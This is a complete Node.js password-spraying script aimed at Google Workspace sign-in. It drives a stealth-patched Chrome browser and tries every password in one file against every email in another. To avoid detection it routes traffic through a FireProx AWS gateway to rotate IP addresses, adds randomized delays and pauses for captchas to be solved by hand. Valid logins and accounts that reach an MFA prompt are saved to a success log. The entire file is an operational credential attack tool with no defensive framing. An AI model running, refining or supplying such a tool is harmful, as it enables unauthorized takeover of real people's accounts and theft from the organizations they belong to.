// G-Suite Password Sprayer v10 - Corrected for Modern Google Login Flow
// This script has been modified to use more robust selectors for the G-Suite login page,
// enhancing its reliability against dynamic UI changes.

const { chromium } = require('patchright');
const fs = require('fs');
const path = require('path');

// --- ADVANCED CONFIGURATION ---
const GATEWAY_URL = "https://81x1qkvptc.execute-api.us-east-2.amazonaws.com/fireprox/"; // IMPORTANT: REPLACE WITH YOUR FIREPROX URL

// This directory will store the persistent Chrome profile.
const USER_DATA_DIR = './chrome_profile_for_sprayer';

const SUCCESS_LOG_FILE = 'successful_logins.txt';
const DELAY_BETWEEN_ATTEMPTS = 7000;
const RANDOM_DELAY_MAX = 5000;

// --- HELPER FUNCTIONS ---
function readLinesFromFile(filePath) {
    if (!fs.existsSync(filePath)) {
        console.error(`[ERROR] File not found: ${filePath}`);
        process.exit(1);
    }
    try {
        const fileContent = fs.readFileSync(filePath, 'utf-8');
        return fileContent.split(/\r?\n/).filter(line => line.trim() !== '');
    } catch (error) {
        console.error(`[ERROR] Could not read file: ${filePath}.`);
        console.error(error.message);
        process.exit(1);
    }
}

function logSuccess(filePath, line) {
    try {
        fs.appendFileSync(filePath, line + '\n', 'utf-8');
    } catch (error) {
        console.error(`[ERROR] Could not write to success log file: ${filePath}`);
        console.error(error.message);
    }
}

function sleep(ms) { return new Promise(resolve => setTimeout(resolve, ms)); }

// --- MAIN LOGIC ---
(async () => {
    const args = process.argv.slice(2);
    if (args.length < 2 || args.length > 3) {
        console.error('[ERROR] Usage: node sprayer.js <emails_file.txt> <passwords_file.txt> [captcha_solve_delay_seconds]');
        console.error('[INFO] The optional third argument is the number of seconds to wait if a password field is not immediately found after email submission.');
        process.exit(1);
    }
    const [EMAILS_FILE, PASSWORDS_FILE, CAPTCHA_SOLVE_DELAY_STR] = args;
    const captchaSolveDelay = CAPTCHA_SOLVE_DELAY_STR ? parseInt(CAPTCHA_SOLVE_DELAY_STR) * 1000 : 0;

    if (isNaN(captchaSolveDelay) || captchaSolveDelay < 0) {
        console.error('[ERROR] Captcha solve delay must be a non-negative number in seconds.');
        process.exit(1);
    }

    const emails = readLinesFromFile(EMAILS_FILE);
    const passwords = readLinesFromFile(PASSWORDS_FILE);

    const targetUrl = GATEWAY_URL || 'https://accounts.google.com/signin/v2/identifier';

    console.log(`[INFO] Loaded ${emails.length} emails and ${passwords.length} passwords.`);
    console.log(`[INFO] Target URL set to: ${targetUrl}`);
    console.log(`[INFO] Applying author's best practice for browser launch.`);
    if (captchaSolveDelay > 0) {
        console.log(`[INFO] Script will pause for ${captchaSolveDelay / 1000} seconds if a password field is not found after email submission.`);
    } else {
        console.log(`[INFO] No specific captcha solve delay provided. Script will proceed without extra delay.`);
    }

    const context = await chromium.launchPersistentContext(USER_DATA_DIR, {
        channel: "chrome",
        headless: false,
        viewport: null,
        ignoreHTTPSErrors: !!GATEWAY_URL
    });

    for (const password of passwords) {
        for (const email of emails) {
            const page = await context.newPage();
            page.setDefaultTimeout(45000);

            console.log(`\n[ATTEMPT] Email: ${email}, Password: ${'*'.repeat(password.length)}`);

            try {
                await context.clearCookies();
                await page.goto(targetUrl, { waitUntil: 'networkidle' });

                // --- STAGE 1: EMAIL SUBMISSION ---
                console.log('[STAGE] Hunting for email input...');
                const emailInputSelector = 'input[type="email"]';
                await page.waitForSelector(emailInputSelector, { state: 'visible', timeout: 10000 });
                await page.fill(emailInputSelector, email);

                const emailNextButton = page.locator('#identifierNext button');
                console.log(`[STAGE] Waiting for and clicking the email "Next" button...`);
                await emailNextButton.click({ timeout: 10000 });

                // --- STAGE 2: TRANSITION & PASSWORD/ERROR HUNT ---
                console.log('[STAGE] Re-hunting for password field or invalid email error...');
                const passwordSelector = 'input[type="password"]';
                const invalidEmailSelector = 'div[role="alert"]:has-text("Couldn\'t find your Google Account")';

                let nextStepOutcome;
                try {
                    nextStepOutcome = await Promise.race([
                        page.waitForSelector(passwordSelector, { state: 'visible', timeout: 7000 }).then(() => 'PASSWORD_FOUND'),
                        page.waitForSelector(invalidEmailSelector, { state: 'visible', timeout: 7000 }).then(() => 'INVALID_EMAIL_FOUND'),
                        sleep(7000).then(() => 'TIMEOUT')
                    ]);
                } catch (e) {
                    nextStepOutcome = 'TIMEOUT';
                }

                if (nextStepOutcome === 'INVALID_EMAIL_FOUND') {
                    console.log('[RESULT] FAILURE - Invalid Email or Account Disabled.');
                    await page.close();
                    continue;
                }

                if (nextStepOutcome === 'TIMEOUT' || !(await page.locator(passwordSelector).isVisible({ timeout: 1000 }))) {
                    console.warn(`[WARNING] Password field not detected for ${email} after email submission.`);
                    if (captchaSolveDelay > 0) {
                        console.log(`[ACTION] Pausing for ${captchaSolveDelay / 1000} seconds. Please solve any captcha in the browser window during this time.`);
                        await sleep(captchaSolveDelay);
                        console.log(`[INFO] Resuming after ${captchaSolveDelay / 1000} second delay.`);
                    } else {
                        console.log(`[INFO] No captcha solve delay specified, attempting to continue without pause.`);
                    }
                }

                let isInvalidEmail = await page.locator(invalidEmailSelector).isVisible({ timeout: 1000 });
                if (isInvalidEmail) {
                    console.log('[RESULT] FAILURE - Invalid Email or Account Disabled.');
                    await page.close();
                    continue;
                }

                let passwordFieldIsVisible = await page.locator(passwordSelector).isVisible({ timeout: 10000 });
                if (!passwordFieldIsVisible) {
                    console.error(`[CRITICAL_ERROR] Password input field still not visible for ${email} after potential delay. Skipping.`);
                    await page.screenshot({ path: `NO_PASSWORD_FIELD_POST_DELAY_${email.replace(/[@.]/g, '_')}.png` });
                    await page.close();
                    continue;
                }

                // --- STAGE 3: PASSWORD SUBMISSION ---
                console.log('[STAGE] Found password context. Entering password...');
                await page.fill(passwordSelector, password, { timeout: 10000 });

                const passwordNextButton = page.locator('#passwordNext button');
                console.log(`[STAGE] Waiting for and clicking the password "Next" button...`);
                await passwordNextButton.click({ timeout: 10000 });

                // --- STAGE 4: FINAL OUTCOME DETECTION ---
                console.log('[STAGE] Detecting final login status...');
                const successSelector = 'a[aria-label*="Google Account"]';
                const wrongPasswordSelector = 'div[role="alert"]:has-text("Wrong password")';
                const mfaSelector = 'div:has-text("Verify it\'s you"), #headingText:has-text("2-Step Verification")';
                const botDetectedSelector = '#captcha-form, h1:has-text("unusual traffic")';

                const outcome = await Promise.race([
                    page.waitForSelector(successSelector, { state: 'visible', timeout: 20000 }).then(() => 'SUCCESS'),
                    page.waitForSelector(wrongPasswordSelector, { state: 'visible', timeout: 20000 }).then(() => 'WRONG_PASSWORD'),
                    page.waitForSelector(mfaSelector, { state: 'visible', timeout: 20000 }).then(() => 'MFA_PROMPT'),
                    page.waitForSelector(botDetectedSelector, { state: 'visible', timeout: 20000 }).then(() => 'BOT_DETECTED'),
                    sleep(25000).then(() => 'TIMEOUT')
                ]);

                // --- Log the result ---
                switch (outcome) {
                    case 'SUCCESS':
                        console.log(`[RESULT] SUCCESS! Valid Credentials Found! -> Email: ${email}, Password: ${password}`);
                        logSuccess(SUCCESS_LOG_FILE, `SUCCESS: Email: ${email}, Password: ${password}`);
                        break;
                    case 'WRONG_PASSWORD':
                        console.log('[RESULT] FAILURE - Wrong Password.');
                        break;
                    case 'MFA_PROMPT':
                        console.log(`[RESULT] MFA PROMPT! Credentials likely valid! -> Email: ${email}, Password: ${password}`);
                        logSuccess(SUCCESS_LOG_FILE, `MFA_PROMPT: Email: ${email}, Password: ${password}`);
                        break;
                    case 'BOT_DETECTED':
                        console.error('[RESULT] BLOCKED - Bot detection triggered. Your IP might be burned.');
                        await page.screenshot({ path: `BLOCKED_${email.replace(/[@.]/g, '_')}.png` });
                        break;
                    default:
                        console.warn(`[RESULT] UNKNOWN/TIMEOUT - Page did not resolve to a known state. Final URL: ${page.url()}`);
                        await page.screenshot({ path: `UNKNOWN_${email.replace(/[@.]/g, '_')}.png` });
                        break;
                }

            } catch (error) {
                console.error(`[CRITICAL_ERROR] An unexpected error occurred for ${email}: ${error.message}`);
                if (!error.message.includes('click failed')) {
                    try {
                        const screenshotPath = `CRITICAL_ERROR_${Date.now()}_${email.replace(/[@.]/g, '_')}.png`;
                        await page.screenshot({ path: screenshotPath });
                        console.log(`[DEBUG] Screenshot saved to ${screenshotPath}`);
                    } catch (screenshotError) {
                        console.error(`[DEBUG] Failed to take screenshot: ${screenshotError.message}`);
                    }
                }
            } finally {
                if (page) await page.close();
                const totalDelay = DELAY_BETWEEN_ATTEMPTS + Math.random() * RANDOM_DELAY_MAX;
                console.log(`[INFO] Waiting for ${Math.round(totalDelay / 1000)}s before next attempt...`);
                await sleep(totalDelay);
            }
        }
    }

    await context.close();
    console.log('\n[INFO] Password spraying complete.');
})();